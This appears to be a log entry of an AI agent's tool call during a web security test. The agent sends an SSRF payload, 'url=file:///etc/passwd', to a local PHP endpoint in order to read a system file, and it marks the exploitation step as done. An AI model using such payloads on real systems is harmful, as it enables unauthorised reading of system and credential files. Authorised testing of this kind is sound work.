# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 预期返回 Invalid port 或协议拦截提示","directly_call_identifier":"ssrf_file_protocol_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=file:///etc/passwd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"vuln_exploit","op":"done"},{"id":"locate_search_func","op":"skip"},{"id":"recon_basic_info","op":"skip"}]}
```

